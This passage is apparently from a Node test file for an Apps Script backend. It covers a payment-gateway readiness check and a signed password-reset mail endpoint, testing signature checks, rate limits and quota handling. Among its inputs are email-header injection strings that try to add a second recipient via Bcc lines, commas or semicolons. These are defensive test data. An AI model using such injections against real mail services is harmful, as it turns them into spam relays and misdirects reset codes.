  const spaced = JSON.parse(sandbox._propCheck());
  check('propcheck flags the name that had a space, so the owner can fix the source',
    spaced.properties.filter((p) => p.nameHadSpace).map((p) => p.name).join(','),
    'OWNER_KEY');
  check('and still reports ok, because _prop found it anyway', spaced.ok, true);

  only(restore);
}

// payready is what the checkout screen asks before it decides whether to offer a
// payment page or the hand-typed UPI route. Getting it wrong is visible to a
// paying customer either way, so both directions are pinned down here — and so is
// the case that costs real money: a gateway configured with no SHARED_SECRET,
// where the payment succeeds and Pro cannot be switched on because this script
// cannot sign the answer.
{
  const restore = Object.assign({}, props);
  const only = (obj) => {
    Object.keys(props).forEach((k) => delete props[k]);
    Object.assign(props, obj);
    sandbox._PROP_CACHE = null;
  };

  only({ OWNER_KEY: 'k', SHARED_SECRET: 's' });
  const none = JSON.parse(sandbox._payReady());
  check('payready says no gateway when no credentials are set', none.gateway, false);
  check('and names no provider, so the screen cannot claim one', none.provider, null);
  check('but still reports signing separately', none.signing, true);

  only({
    OWNER_KEY: 'k',
    SHARED_SECRET: 's',
    PHONEPE_CLIENT_ID: 'SU2506',
    PHONEPE_CLIENT_SECRET: 'shh',
  });
  const ready = JSON.parse(sandbox._payReady());
  check('payready says yes once PhonePe credentials and a secret are both there',
    ready.gateway, true);
  check('and names the provider it would use', ready.provider, 'phonepe');

  only({ OWNER_KEY: 'k', PHONEPE_CLIENT_ID: 'SU2506', PHONEPE_CLIENT_SECRET: 'shh' });
  const unsigned = JSON.parse(sandbox._payReady());
  check('a gateway with no SHARED_SECRET is NOT ready, because Pro could not be granted',
    unsigned.gateway, false);
  check('and the missing piece is reported, not hidden', unsigned.signing, false);

  only({ OWNER_KEY: 'k', SHARED_SECRET: 's', RAZORPAY_KEY_ID: 'rzp', RAZORPAY_KEY_SECRET: 'x' });
  check('an existing Razorpay account is still recognised',
    JSON.parse(sandbox._payReady()).provider, 'razorpay');

  check('payready never mentions a credential, whatever is configured',
    sandbox._payReady().indexOf('shh') === -1
      && sandbox._payReady().indexOf('SU2506') === -1, true);

  only(restore);
}

// resetmail is the whole backend behind "email me a code". It is also the only
// thing in this file that sends mail from the owner's own Google account, so the
// interesting checks are not "does it work" but "what can a stranger make it do":
// can they put their own words in the message, reach a second recipient, drain the
// owner's daily quota, or send at all without the secret.
{
  const restore = Object.assign({}, props);
  const only = (obj) => {
    Object.keys(props).forEach((k) => delete props[k]);
    Object.assign(props, obj);
    sandbox._PROP_CACHE = null;
  };

  /** Signs a body the way the app does, with resetmail's own domain prefix. */
  const sign = (body, secret) => crypto
    .createHmac('sha256', Buffer.from(secret, 'utf8'))
    .update(Buffer.from('resetmail-v1|' + body, 'utf8'))
    .digest('hex');

  /** One request, signed correctly unless told otherwise. */
  const ask = (obj, opts) => {
    const o = opts || {};
    const body = typeof obj === 'string' ? obj : JSON.stringify(obj);
    const sig = 'sig' in o ? o.sig : sign(body, o.secret || SECRET);
    return JSON.parse(sandbox._resetMail({
      postData: { contents: body },
      parameter: { action: 'resetmail', sig: sig },
    }));
  };

  const fresh = () => {
    cache.clear();
    mail.reset();
    only({ OWNER_KEY: 'k', SHARED_SECRET: SECRET });
  };

  fresh();
  const ok = ask({ app: 'SITEBAHI', email: 'Ramesh@Example.com', code: '481902' });
  check('a signed request sends one mail', ok.ok === true && mail.sent.length === 1, true);
  check('to the address that asked, folded to lower case', mail.sent[0].to, 'ramesh@example.com');
  check('with the code in it', mail.sent[0].body.indexOf('481902') >= 0, true);
  check('and a subject that says what it is', mail.sent[0].subject, 'Your password reset code');
  check('sent under the app name', mail.sent[0].name, 'SITEBAHI');
  // The mail has to be readable by somebody who did NOT ask for it, because that
  // is who a reset mail reaches when an address is typed wrong or guessed.
  check('and it says plainly that nothing has happened yet',
    /not you/i.test(mail.sent[0].body) && /has not changed/i.test(mail.sent[0].body), true);

  fresh();
  check('an unsigned request sends nothing',
    ask({ email: 'a@b.com', code: '111111' }, { sig: '' }).error === 'bad signature'
      && mail.sent.length === 0, true);

  fresh();
  check('a request signed with the wrong secret sends nothing',
    ask({ email: 'a@b.com', code: '111111' }, { secret: 'not-the-secret' }).error === 'bad signature'
      && mail.sent.length === 0, true);

  // Unlike an event, this is not waved through when the script has no secret. An
  // unsigned event costs the owner a junk row; an open mail relay costs them their
  // sending reputation.
  cache.clear();
  mail.reset();
  only({ OWNER_KEY: 'k' });
  check('with no SHARED_SECRET at all, nothing is sent — not even a signed request',
    ask({ email: 'a@b.com', code: '111111' }).error === 'bad signature'
      && mail.sent.length === 0, true);
  // The four ways to smuggle a second recipient or a header past a naive check.
  fresh();
  [
    'a@b.com, evil@elsewhere.com',
    'a@b.com\nBcc: evil@elsewhere.com',
    'a@b.com>, <evil@elsewhere.com',
    'a@b.com;evil@elsewhere.com',
  ].forEach((addr) => {
    check('a second recipient cannot be smuggled in: ' + JSON.stringify(addr),
      ask({ email: addr, code: '111111' }).error, 'bad-email');
  });
  check('and none of those sent anything', mail.sent.length, 0);

  fresh();
  ['12345', '1234567', '12a456', '', '000000\nBcc: x@y.com'].forEach((c) => {
    check('a code that is not six digits is refused: ' + JSON.stringify(c),
      ask({ email: 'a@b.com', code: c }).error, 'bad-code');
  });
  check('so nothing went out', mail.sent.length, 0);

  // The one that would make this a spam cannon: any field of the request reaching
  // the message. There is none — the wording is a constant in Code.gs.
  fresh();
  ask({
    app: 'BUY CHEAP PILLS',
    email: 'a@b.com',
    code: '222222',
    subject: 'BUY CHEAP PILLS',
    body: 'BUY CHEAP PILLS',
    message: 'BUY CHEAP PILLS',
    name: 'BUY CHEAP PILLS',
  });
  check('no field of the request can put words in the mail',
    JSON.stringify(mail.sent[0]).indexOf('CHEAP') === -1, true);

  fresh();
  check('an empty body is refused', ask('').error, 'empty body');
  check('an oversized body is refused before the HMAC walks it',
    ask('{"email":"a@b.com","code":"111111","pad":"' + 'x'.repeat(1100) + '"}').error,
    'body too large');
  // Each new code invalidates the last, so an attacker who cannot read the codes
  // can still keep the real owner from ever using theirs by tapping the button in
  // a loop. This is the brake on that.
  fresh();
  for (let i = 0; i < 3; i++) ask({ email: 'a@b.com', code: '33333' + i });
  check('three codes to one address are allowed', mail.sent.length, 3);
  const fourth = ask({ email: 'a@b.com', code: '333334' });
  check('the fourth is refused', fourth.error, 'too-many');
  check('and says how long to wait', fourth.retryMinutes, 30);
  check('still three mails, not four', mail.sent.length, 3);
  check('another address is unaffected',
    ask({ email: 'other@b.com', code: '444444' }).ok, true);

  // The per-address limit alone does not protect the owner: three each across many
  // addresses would empty a consumer Gmail's ~100/day. This is what does.
  fresh();
  for (let i = 0; i < 40; i++) ask({ email: 'p' + i + '@b.com', code: '555555' });
  check('the daily cap holds at forty', mail.sent.length, 40);
  check('and the forty-first is refused by name',
    ask({ email: 'p99@b.com', code: '555555' }).error, 'daily-cap');

  // Google's quota is shared with everything else the owner uses that account for,
  // so it can be gone before this script's own cap is reached.
  fresh();
  mail.quota = 1;
  check('a nearly-spent Google quota refuses rather than throwing',
    ask({ email: 'a@b.com', code: '666666' }).error, 'quota');

  // MailApp puts the recipient address in some of its exception messages, and this
  // reply goes back over the wire to whoever asked.
  fresh();
  mail.fail = 'Invalid email: victim@example.com';
  const broke = ask({ email: 'a@b.com', code: '777777' });
  check('a failed send answers a plain code', broke.error, 'send-failed');
  check('and does not echo the exception back over the wire',
    JSON.stringify(broke).indexOf('victim@example.com') === -1, true);
  // The four things one secret signs. A signature over any of the other three must
  // not be usable to send mail.
  fresh();
  const rbody = JSON.stringify({ email: 'a@b.com', code: '888888' });
  ['event-v1|', 'pay-v1|', 'coupon-v1|', ''].forEach((prefix) => {
    const wrong = crypto.createHmac('sha256', Buffer.from(SECRET, 'utf8'))
      .update(Buffer.from(prefix + rbody, 'utf8')).digest('hex');
    check('a ' + (prefix || 'bare') + ' signature cannot send mail',
      ask(rbody, { sig: wrong }).error, 'bad signature');
  });
  check('and none of them did', mail.sent.length, 0);

  // doPost has to route it, or none of the above is reachable in production.
  fresh();
  const routed = JSON.parse(sandbox.doPost({
    postData: { contents: rbody },
    parameter: { action: 'resetmail', sig: sign(rbody, SECRET) },
  }));
  check('doPost routes action=resetmail', routed.ok === true && mail.sent.length === 1, true);

  // The cache key is a hash, because "who asked for a password reset" has no
  // business being legible in a store that is not a secret store.
  fresh();
  ask({ email: 'ramesh@example.com', code: '999999' });
  check('the address is not written into the cache in the clear',
    Object.keys(cache.store).join('|').indexOf('ramesh') === -1, true);

  cache.clear();
  mail.reset();
  only(restore);
}

console.log(failed ? `\n${failed} check(s) FAILED` : '\nall checks passed');
process.exit(failed ? 1 : 0);
